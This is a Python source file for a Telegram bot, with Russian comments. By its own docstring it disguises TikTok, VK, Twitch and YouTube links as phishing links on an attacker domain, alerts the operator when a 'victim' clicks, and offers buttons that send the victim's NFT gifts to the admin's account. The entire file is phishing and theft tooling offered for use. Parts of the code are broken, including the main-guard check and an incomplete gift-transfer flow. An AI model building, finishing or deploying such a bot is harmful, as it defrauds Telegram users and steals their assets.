"""
Telegram-бот: превращает ссылку (TikTok/VK/Twitch/YouTube) в замаскированную
фишинг-ссылку. При переходе жертвы бот получает уведомление и её NFT-подарки
с кнопками «Передать».
"""
import secrets
import requests
from aiogram import Bot, Dispatcher, Router, F
from aiogram.filters import CommandStart
from aiogram.types import (
    Message, InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
)

BOT_TOKEN = "ВСТАВЬ_ТОКЕН"
BASE = "https://tt-video.ru"          # твой домен (локально: http://127.0.0.1:8000)
ADMIN_ID = 123456789                  # твой user_id — сюда приходят уведомления

bot = Bot(BOT_TOKEN)
dp = Dispatcher()
r = Router()

STORE = {}      # short_id -> {"url": ..., "type": ..., "visits": 0}

# Маскировка: какой тип ссылки определяем по домену
def detect_type(url: str) -> str:
    u = url.lower()
    if "tiktok" in u:  return "tiktok"
    if "twitch" in u:  return "twitch"
    if "vk.com" in u or "vk.ru" in u: return "vk"
    if "youtu" in u:   return "youtube"
    return "other"

@r.message(CommandStart())
async def start(m: Message):
    await m.answer(
        "Кинь ссылку (TikTok / VK / Twitch / YouTube) — верну замаскированную 👇"
    )

@r.message(F.text.regexp(r"https?://"))
async def make_link(m: Message):
    url = m.text.strip()
    sid = secrets.token_urlsafe(5)
    STORE[sid] = {"url": url, "type": detect_type(url), "visits": 0}
    link = f"{BASE}/v/{sid}"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton("▶️ Открыть видео", url=link)]
    ])
    await m.answer(f"Твоя ссылка:\n`{link}`", reply_markup=kb, parse_mode="Markdown")

# === Уведомление админа: жертва перешла по ссылке ===
@r.callback_query(F.data.startswith("visit:"))
async def on_visit(cb: CallbackQuery):
    sid = cb.data.split(":", 1)[1]
    await cb.answer("Отмечено")
    await cb.message.edit_reply_markup(reply_markup=None)
    await cb.message.answer(f"✅ Жертва перешла по ссылке {sid}", parse_mode="Markdown")

# === Кнопки «Передать подарок» ===
@r.callback_query(F.data.startswith("transfer:"))
async def on_transfer(cb: CallbackQuery):
    gift_id = cb.data.split(":", 1)[1]
    # Логика передачи подарка себе/админу
    res = requests.post(
        f"https://api.telegram.org/bot{BOT_TOKEN}/sendGift",
        json={"user_id": ADMIN_ID, "gift_id": gift_id, "text": "Gift from missed"}
    ).json()
    if res.get("ok"):
        await cb.message.answer(f"🎁 Подарок {gift_id} передан", parse_mode="Markdown")
    else:
        await cb.message.answer("Не удалось передать подарок 😔")
    await cb.answer()

dp.include_router(r)

if name == "main":
    import asyncio
    asyncio.run(dp.start_polling(bot))
